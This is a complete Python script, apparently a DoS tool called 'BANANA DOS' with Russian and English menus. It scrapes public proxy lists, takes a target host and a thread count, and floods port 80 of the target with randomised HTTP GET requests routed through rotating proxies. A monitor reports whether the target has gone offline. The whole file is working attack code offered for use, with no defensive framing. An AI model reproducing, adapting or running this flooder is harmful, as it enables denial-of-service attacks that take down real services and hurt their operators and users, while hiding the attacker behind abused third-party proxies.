import socket, threading, random, urllib.parse, time, requests, os

# --- Конфигурация источников ---
SOURCES = [
    "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=all",
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt"
]

LANGS = {
    "ru": {
        "title": "BANANA DOS: FINAL VERSION",
        "target": "Цель", "port": "Порт", "status": "Статус",
        "success": "Успешно", "failed": "Ошибки", "proxies": "Пул прокси",
        "stop_msg": "\n[!!!] КРИТИЧЕСКАЯ ОШИБКА: ПРОКСИ ЗАКОНЧИЛИСЬ. ОСТАНОВКА...",
        "online": "В СЕТИ ✅", "offline": "ЛЕЖИТ 💀",
        "input_target": "Введите IP/URL: ", "input_threads": "Потоки: "
    },
    "en": {
        "title": "BANANA DOS: FINAL VERSION",
        "target": "Target", "port": "Port", "status": "Status",
        "success": "Success", "failed": "Failed", "proxies": "Proxy Pool",
        "stop_msg": "\n[!!!] CRITICAL ERROR: NO PROXIES LEFT. SHUTTING DOWN...",
        "online": "ONLINE ✅", "offline": "OFFLINE 💀",
        "input_target": "Enter IP/URL: ", "input_threads": "Threads: "
    }
}

print("1. En | 2. Ru"); choice = input("> "); L = LANGS["ru"] if choice == "2" else LANGS["en"]

stats = {"success": 0, "failed": 0, "target_status": "...", "proxies_alive": 0}
proxies = []
lock = threading.Lock()
running = True # Флаг работы скрипта

def fetch_proxies():
    global proxies
    all_p = []
    for url in SOURCES:
        try:
            r = requests.get(url, timeout=7)
            all_p.extend(r.text.splitlines())
        except: continue
    
    with lock:
        new_proxies = list(set(all_p))
        if not new_proxies and not proxies:
            return False # Прокси не найдены совсем
        proxies = new_proxies
        stats["proxies_alive"] = len(proxies)
        return True

def check_target(ip, port):
    while running:
        try:
            with socket.create_connection((ip, port), timeout=3): stats["target_status"] = L["online"]
        except: stats["target_status"] = L["offline"]
        time.sleep(10)

def ui_monitor(ip, port):
    while running:
        os.system('cls' if os.name == 'nt' else 'clear')
        print(f"========================================\n       🍌 {L['title']} 🍌\n========================================")
        print(f" {L['target']}: {ip}:{port} | {L['status']}: {stats['target_status']}")
        print(f"----------------------------------------")
        print(f" {L['success']}: {stats['success']} | {L['failed']}: {stats['failed']}")
        print(f" {L['proxies']}: {stats['proxies_alive']}")
        print(f"========================================")
        time.sleep(1)

def attack_logic(ip, port):
    global running
    while running:
        if not proxies:
            # Попытка экстренной дозагрузки
            if not fetch_proxies():
                print(L["stop_msg"])
                running = False
                os._exit(0) # Жесткий выход
            continue

        proxy = random.choice(proxies)
        try:
            p_h, p_p = proxy.split(':')
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(4)
            s.connect((p_h, int(p_p)))
            
            payload = (f"GET /?{random.getrandbits(32)} HTTP/1.1\r\nHost: {ip}\r\n\r\n").encode()
            s.send(payload)
            with lock: stats["success"] += 1
            s.close()
        except:
            with lock:
                stats["failed"] += 1
                if proxy in proxies: proxies.remove(proxy)
                stats["proxies_alive"] = len(proxies)

# --- Старт ---
try:
    t_in = input(L["input_target"]).strip()
    if "://" in t_in: t_in = urllib.parse.urlparse(t_in).hostname
    t_ip = socket.gethostbyname(t_in)
    t_threads = int(input(L["input_threads"]))
except: exit("Input Error")

if not fetch_proxies():
    exit("No proxies found at start.")

threading.Thread(target=check_target, args=(t_ip, 80), daemon=True).start()
threading.Thread(target=ui_monitor, args=(t_ip, 80), daemon=True).start()

for _ in range(t_threads):
    threading.Thread(target=attack_logic, args=(t_ip, 80), daemon=True).start()

while running:
    # Если прокси критически мало, пытаемся обновить в фоне
    if stats["proxies_alive"] < 10:
        fetch_proxies()
    time.sleep(5)

